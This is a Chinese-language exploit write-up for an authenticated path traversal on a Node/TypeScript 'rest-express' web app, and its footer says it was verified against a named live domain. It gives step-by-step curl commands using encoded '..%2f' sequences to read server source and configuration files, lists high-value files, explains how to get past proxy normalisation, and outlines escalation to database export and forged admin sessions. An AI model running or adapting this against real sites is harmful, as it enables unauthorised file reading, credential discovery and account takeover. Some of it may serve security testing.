# 认证后 /uploads/:userId/:filename 路径穿越 → 任意文件读取（rest-express / Node+TS 自研站形态）

## 前置条件
1. 目标有自助注册接口 `POST /api/signup`，注册无需邮箱验证（emailVerified 直接 true）。
2. 拿到该普通用户的会话 Cookie（express-session 的 `connect.sid`）。
3. 知道自己的 userId（注册响应 body 里的 `id`，uuid 格式），用于拼 `/uploads/{userId}/` 路径。

## 复现步骤

### 1) 注册新号拿会话（自己注册，勿复用他人凭据）
```http
POST /api/signup HTTP/2
Host: <TARGET>
Content-Type: application/json

{"email":"<新邮箱>","password":"<新密码>","firstName":"Qa","lastName":"Worker"}
```
→ `200`，`Set-Cookie: connect.sid=s%3A...`；body 返回 `{"id":"<uuid>",...}` ← 记下该 id 作为 userId。

### 2) 穿越读应用根目录文件（判据步）
filename 段未做路径规范化，URL 编码的 `../` 原样透传到文件系统层：
```bash
curl -s -b cj.txt "https://<TARGET>/uploads/<userId>/..%2f..%2fpackage.json"
```
→ `200` + JSON 内容 `{"name":"rest-express","type":"module","scripts":{"dev":"NODE_ENV=development tsx server/index.ts"}...}` = 穿越成立。

对照基线：
- `GET /uploads/<userId>/不存在文件` → 404；
- 不带 Cookie → 401/302（该入口需认证）。

### 3) 读服务端源码/配置（路径中的 `/` 也编码为 `%2f`）
```bash
curl -s -b cj.txt "https://<TARGET>/uploads/<userId>/..%2f..%2fserver%2fdb.ts"
```
→ `200`: `import pg from 'pg'; ... new Pool({ connectionString: process.env.DATABASE_URL, ssl: process.env.DATABASE_URL.includes('neon.tech') ? ... })`

高价值文件清单（rest-express / Replit 形态适用）：
| 文件 | 价值 |
|---|---|
| `package.json` | 应用名/依赖/启动脚本，确认应用形态 |
| `server/index.ts` | 路由表与静态目录挂载点 |
| `server/db.ts` | `DATABASE_URL`（Postgres/Neon）连接方式 → 直连导库跳板 |
| `server/adminAuth.ts` | 管理员鉴权：独立 `admin-token` Cookie + `admin_sessions` 表（`SELECT admin_id,email FROM admin_sessions WHERE token=$1`），handleAdminLogin → getAdminByEmail + bcrypt；拿到库写权即可伪造管理员 |
| `server/localAuth.ts` | 本地登录实现 |
| `shared/schema.ts` | 库表结构定义 |

## 判据
- `..%2f..%2fpackage.json` 返回 200 且 body 是应用 package.json 原文 → 穿越成立；
- 读 `server/*.ts` 返回 TS 源码原文 → 任意文件读取成立。

## 失败时的常见原因
- 未带会话 Cookie → 401/重定向：先完成第 1 步并 `-b` 带上 cookie；
- `../` 层数不对 → 404：本形态 uploads 在应用根下一层，两层 `../` 达根；其他部署按深度增减；
- 用未编码 `../` 或 `%2e%2e%2f` 变体被前置 nginx 归一化 → 404：改用 `..%2f`（编码分隔斜杠）形式；
- userId 错误（不存在/他人 id）→ 404：必须用注册响应里的 `id`；
- 绝对路径写法（`/uploads/<id>/etc/passwd`）无效：必须以 `../` 开头相对穿越。

## 后续价值
- `server/db.ts` 指明连接串来自 env `DATABASE_URL`（Neon/Postgres），为直连导出业务库提供配置线索；
- `adminAuth.ts` 泄露管理员会话机制（admin-token + admin_sessions 表），拿到库写权限后可伪造管理员会话。

---
实测溯源：2026-11-06 于测试机（Windows, curl 8.x 经 HTTPS）对 https://4cardsexchange.com 验证（task#42 finding_id=274，finding_checks.verdict=verified、findings.status=confirmed）；会话 Cookie 存于工作目录 cj.txt，源码副本落盘 server_db.ts / server_adminAuth.ts 等。
